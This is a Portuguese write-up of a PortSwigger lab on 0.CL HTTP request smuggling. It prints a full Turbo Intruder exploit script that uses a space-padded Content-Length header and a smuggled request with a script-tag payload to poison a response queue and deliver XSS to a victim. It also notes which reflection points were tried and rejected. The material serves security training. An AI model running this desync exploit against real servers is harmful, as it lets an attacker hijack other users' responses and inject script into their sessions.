# 0.CL Request Smuggling — PortSwigger Web Security Academy

## Objetivo
Envenenar a fila de respostas (response queue poisoning) de um pool de conexões reaproveitadas entre o servidor front-end e o back-end, explorando uma discrepância de parsing de HTTP (request smuggling) do tipo **0.CL**. O objetivo final do lab é fazer com que um usuário vítima (Carlos) execute `alert()` no navegador dele, através de uma resposta HTTP que não era destinada a ele.

## Contexto rápido: o que é 0.CL
Diferente das variantes clássicas de request smuggling (CL.TE / TE.CL), onde a ambiguidade vem da combinação de dois headers (`Content-Length` e `Transfer-Encoding`), o **0.CL** explora uma situação em que o front-end **ignora silenciosamente** um `Content-Length` malformado — tratando a request como se não tivesse corpo nenhum (CL = 0) — enquanto o back-end interpreta o mesmo header normalmente e fica esperando o corpo declarado. Essa técnica foi documentada por James Kettle (PortSwigger Research) no paper *"HTTP/1.1 Must Die"*.

## Vulnerabilidade identificada
O servidor front-end aceita e **ignora silenciosamente** o header quando escrito com um espaço antes dos dois-pontos:

```
Content-Length : 76
```

Esse espaço faz com que o front-end não reconheça isso como um header `Content-Length` válido (achando, na prática, que a request não tem corpo). O back-end, porém, interpreta o header normalmente e espera os 76 bytes declarados — gerando a discrepância de parsing necessária para o desync.

Para explorar isso de forma confiável, é necessário que as duas requests (a que "engana" o front-end e a que carrega o payload) **reaproveitem a mesma conexão TCP** no back-end — por isso foi usada a ferramenta **Turbo Intruder** (extensão do Burp Suite), que permite controlar manualmente conexões, pipelining e o `Content-Length` declarado em cada request, algo que o Repeater sozinho não oferece.

## Passo 1 — Encontrar um early-response gadget
Antes de confirmar o desync, é necessário um recurso que o back-end responda rapidamente, sem ficar esperando corpo nenhum — isso "destrava" a conexão presa esperando os bytes do `Content-Length` malformado. Testei o endpoint `/resources/null`, que respondia com um `302 Found` instantâneo — confirmando que ele servia bem como early-response gadget.

## Passo 2 — Confirmar o desync (script de calibração)
Abaixo, o script usado para confirmar que a discrepância de parsing realmente acontecia, observando se bytes de uma request vazavam para dentro de outra na mesma conexão:

<br>
<img width="1595" height="1039" alt="image" src="https://github.com/user-attachments/assets/c44d49bf-af4f-4255-9be0-4895e97e7403" />
<br>
<img width="1598" height="540" alt="image" src="https://github.com/user-attachments/assets/92fb36cd-6607-4c72-92b1-de831ac7cc2b" />
<br>
<img width="1596" height="1038" alt="image" src="https://github.com/user-attachments/assets/106376da-dc57-473b-b7c1-3c27495744a7" />
<br>
<img width="1596" height="1038" alt="image" src="https://github.com/user-attachments/assets/2371b098-7ddc-4c39-a69d-fb7c96a1513b" />
<br>

Durante essa fase, testei múltiplos pontos de reflexão antes de confirmar a estratégia final — documentando isso aqui porque é útil para quem for reproduzir esse processo em outro alvo:

- **Comentário de post** (`/post/comment`): entrada refletida, porém com **encoding completo** de caracteres especiais (`<`, `>`, `"` viravam `&lt;`, `&gt;`, `&quot;`) — rota descartada para XSS direto.
- **404 genérico**: corpo fixo `"Not Found"`, sem nenhum eco do path requisitado — descartado.
- **Redirect de barra** (`/resources/labheader/js` → `/resources/labheader/js/`): o parâmetro aparecia apenas no header `Location`, que nunca executa JavaScript — descartado.
- **Arquivo `.js` estático** (`labHeader.js`): continha um sink interessante de DOM XSS (`innerHTML = evt.data` recebendo dados de WebSocket), mas sem nenhum ponto de reflexão de request HTTP — fora do escopo desse vetor específico.

## Passo 3 — Script final de exploração
Depois de mapear a estrutura correta de headers (incluindo remover duplicações de `Host` que inicialmente causavam `421 Misdirected Request`), cheguei ao script abaixo:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           requestsPerConnection=1,
                           engine=Engine.BURP,
                           pipeline=False,
                           maxRetriesPerRequest=0,
                           timeout=15
                           )

    host = '0aa90002047313a180e40319006e0073.web-security-academy.net'

    attack1 = '''GET /resources/labheader/js/labHeader.js HTTP/1.1
Host: ''' + host + '''
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (Android 15.0.0 r12; Mobile; rv:144.0) Gecko/144.0 Firefox/144.0
Connection: keep-alive
Cache-Control: max-age=0
Content-Length : 76

'''

    attack2 = '''GET /resources/labheader/js/labHeader.js HTTP/1.1
Content-Length: 1234
X: GET /resources/css/labsBlog.css HTTP/1.1
Host: ''' + host + '''
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (Android 15.0.0 r12; Mobile; rv:144.0) Gecko/144.0 Firefox/144.0
Cache-Control: max-age=0

HEAD /post/comment/confirmation?postId=4 HTTP/1.1
Host: ''' + host + '''
Connection: keep-alive

GET /resources?<script>alert(1)</script>'''+('A'*6500)+''' HTTP/1.1
X: Y'''

    victim = '''GET / HTTP/1.1
Host: ''' + host + '''
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US,en;q=0.9
User-Agent: Mozilla/5.0 (Android 15.0.0 r12; Mobile; rv:144.0) Gecko/144.0 Firefox/144.0
Connection: close
Cache-Control: max-age=0

'''

    while True:
        for x in range(7):
            engine.queue(attack1, label='attack1')
            engine.queue(attack2, label='attack2')


def handleResponse(req, interesting):
    if req.label == 'attack2' and 'text/css' in req.response:
        req.label = 'attack2-success'

    table.add(req)

    if req.label == 'victim' and (req.status == 404 or b'alert' in req.response):
        req.engine.cancel()
```

**Como funciona**: `attack1` é o gadget que confunde o front-end sobre o corpo da request (via o espaço no `Content-Length`). `attack2` carrega, dentro do que o front-end acredita ser "corpo" da request anterior, uma request HTTP completa extra (escondida após uma linha em branco) — fazendo o back-end processar uma request a mais do que o front-end sabe que existe. Isso desalinha a fila de respostas, e a resposta "sobrando" (contendo o payload `<script>alert(1)</script>`) acaba sendo entregue à próxima vítima que reutilizar aquela conexão.

## Resultado
<br>
<img width="1920" height="949" alt="image" src="https://github.com/user-attachments/assets/9395530e-cf3e-4c04-89f0-65ea1f665283" />
<br>
<img width="1920" height="934" alt="image" src="https://github.com/user-attachments/assets/a47dd661-2c7a-40ba-90d9-b9589e538825" />
<br>

Lab resolvido com sucesso — `alert()` disparado no navegador do Carlos através da resposta envenenada.

## Lições aprendidas
- Infraestruturas que combinam **HTTP/1.1** entre front-end e back-end podem sofrer **0.CL request smuggling** quando o front-end trata headers malformados (como `Content-Length` com espaço antes dos dois-pontos) de forma permissiva, enquanto o back-end os interpreta normalmente.
- Confirmar o desync é uma etapa **separada** de explorá-lo — é possível ter uma discrepância de parsing real sem ainda ter uma estratégia de exploração funcional.
- Nem todo ponto de reflexão de input é explorável: encoding contextual (como visto no comentário de post) pode neutralizar completamente uma tentativa de XSS refletido, exigindo buscar vetores alternativos (nesse caso, queue poisoning em vez de reflexão direta).
- A extensão **Turbo Intruder** é essencial para esse tipo de ataque porque dá controle fino sobre `Content-Length` declarado, reaproveitamento de conexão e pipelining — controles que o Repeater não oferece.

## Referências
- James Kettle — *HTTP/1.1 Must Die: The Desync Endgame*: https://portswigger.net/research/http1-must-die
- PortSwigger Blog — *HTTP/1.1 Must Die: Conquering the 0.CL Challenge*: https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge
- Lab: https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-0cl-request-smuggling
